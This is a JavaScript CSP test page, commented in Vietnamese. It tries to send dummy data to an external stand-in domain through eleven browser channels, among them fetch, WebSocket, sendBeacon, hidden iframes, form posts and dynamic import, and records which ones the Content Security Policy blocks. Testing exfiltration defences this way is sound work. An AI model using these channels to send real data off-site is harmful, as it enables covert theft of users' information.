// Phép thử S1 – phần 2: cố gửi dữ liệu ra tên miền khác bằng mọi đường. Mỗi đường dùng một tên
// miền con riêng để biết sự kiện "securitypolicyviolation" thuộc đường nào.
// Kết quả "Bị chặn" = trình duyệt báo vi phạm CSP cho đúng tên miền con đó.
import { ThemHang, GanTrangThai, MIEN_NGOAI } from './tien-ich.js';

const BANG = 'bang-gui';
const DU_LIEU_GIA = encodeURIComponent('du-lieu-gia-S1');
const THOI_GIAN_CHO_MS = 4000;

const viPhamTheoMien = new Map();
document.addEventListener('securitypolicyviolation', (suKien) => {
  let mien = '';
  try { mien = new URL(suKien.blockedURI).hostname; } catch { mien = suKien.blockedURI; }
  if (!viPhamTheoMien.has(mien)) viPhamTheoMien.set(mien, suKien.effectiveDirective || suKien.violatedDirective);
});

const loiTheoDuong = new Map();
function GhiLoi(ma, loi) {
  if (!loiTheoDuong.has(ma)) loiTheoDuong.set(ma, `${loi && loi.name ? loi.name : 'lỗi'}${loi && loi.message ? `: ${loi.message}` : ''}`);
}

const Url = (ma, duong = '/') => `https://${ma}.${MIEN_NGOAI}${duong}?d=${DU_LIEU_GIA}`;

const CAC_DUONG = [
  { ma: 'fetch', ten: 'fetch()', chiThi: 'connect-src', Thu: () => fetch(Url('fetch'), { method: 'POST', body: 'du-lieu-gia' }).catch((l) => GhiLoi('fetch', l)) },
  {
    ma: 'xhr', ten: 'XMLHttpRequest', chiThi: 'connect-src', Thu: () => {
      const xhr = new XMLHttpRequest();
      xhr.open('POST', Url('xhr'));
      xhr.onerror = () => GhiLoi('xhr', { name: 'onerror' });
      xhr.send('du-lieu-gia');
    },
  },
  {
    ma: 'ws', ten: 'WebSocket', chiThi: 'connect-src', Thu: () => {
      const ws = new WebSocket(`wss://ws.${MIEN_NGOAI}/?d=${DU_LIEU_GIA}`);
      ws.onerror = () => GhiLoi('ws', { name: 'onerror' });
    },
  },
  { ma: 'beacon', ten: 'navigator.sendBeacon', chiThi: 'connect-src', Thu: () => { if (!navigator.sendBeacon(Url('beacon'), 'du-lieu-gia')) GhiLoi('beacon', { name: 'trả false' }); } },
  {
    ma: 'sse', ten: 'EventSource', chiThi: 'connect-src', Thu: () => {
      const nguon = new EventSource(Url('sse'));
      nguon.onerror = () => { GhiLoi('sse', { name: 'onerror' }); nguon.close(); };
    },
  },
  {
    ma: 'img', ten: 'Ảnh (new Image)', chiThi: 'img-src', Thu: () => {
      const anh = new Image();
      anh.onerror = () => GhiLoi('img', { name: 'onerror' });
      anh.src = Url('img', '/a.png');
    },
  },
  {
    ma: 'font', ten: 'Phông (FontFace)', chiThi: 'font-src', Thu: () => {
      new FontFace('PhongNgoai', `url(${Url('font', '/a.woff2')})`).load().catch((l) => GhiLoi('font', l));
    },
  },
  {
    ma: 'form', ten: 'Biểu mẫu (form.submit)', chiThi: 'form-action', Thu: () => {
      const khung = document.createElement('iframe');
      khung.name = 'khung-dich-bieu-mau';
      khung.hidden = true;
      document.body.appendChild(khung);
      const bieuMau = document.createElement('form');
      bieuMau.method = 'post';
      bieuMau.action = Url('form');
      bieuMau.target = 'khung-dich-bieu-mau';
      const o = document.createElement('input');
      o.name = 'd';
      o.value = 'du-lieu-gia';
      bieuMau.appendChild(o);
      document.body.appendChild(bieuMau);
      bieuMau.submit();
    },
  },
  {
    ma: 'iframe', ten: 'Khung (iframe)', chiThi: 'frame-src (default-src)', Thu: () => {
      const khung = document.createElement('iframe');
      khung.hidden = true;
      khung.src = Url('iframe');
      document.body.appendChild(khung);
    },
  },
  { ma: 'script', ten: 'Mã ngoài (import())', chiThi: 'script-src', Thu: () => import(Url('script', '/m.js')).catch((l) => GhiLoi('script', l)) },
  {
    ma: 'css', ten: 'Kiểu ngoài (<link rel=stylesheet>)', chiThi: 'style-src', Thu: () => {
      const lienKet = document.createElement('link');
      lienKet.rel = 'stylesheet';
      lienKet.href = Url('css', '/a.css');
      lienKet.onerror = () => GhiLoi('css', { name: 'onerror' });
      document.head.appendChild(lienKet);
    },
  },
];

async function Chay() {
  for (const duong of CAC_DUONG) {
    const hang = ThemHang(BANG, [duong.ten, duong.chiThi, 'Đang thử…', ''], 'cho');
    hang.dataset.duong = duong.ma;
    try {
      duong.Thu();
    } catch (loi) {
      GhiLoi(duong.ma, loi);
    }
  }
  await new Promise((xong) => setTimeout(xong, THOI_GIAN_CHO_MS));
  let soBiChan = 0;
  for (const duong of CAC_DUONG) {
    const hang = document.querySelector(`#${BANG} tr[data-duong="${duong.ma}"]`);
    const chiThiViPham = viPhamTheoMien.get(`${duong.ma}.${MIEN_NGOAI}`);
    const biChan = Boolean(chiThiViPham);
    if (biChan) soBiChan++;
    hang.children[2].textContent = biChan ? 'Bị chặn' : 'KHÔNG thấy báo chặn';
    hang.children[3].textContent = [chiThiViPham ? `CSP báo vi phạm ${chiThiViPham}` : '', loiTheoDuong.get(duong.ma) || ''].filter(Boolean).join(' · ');
    hang.dataset.trangThai = biChan ? 'dat' : 'khong-dat';
    GanTrangThai(hang.children[2], hang.dataset.trangThai);
  }
  const trangThai = document.getElementById('trang-thai-gui');
  trangThai.textContent = `Xong: ${soBiChan}/${CAC_DUONG.length} đường bị chặn.`;
  document.body.dataset.guiXong = '1';
}

Chay();
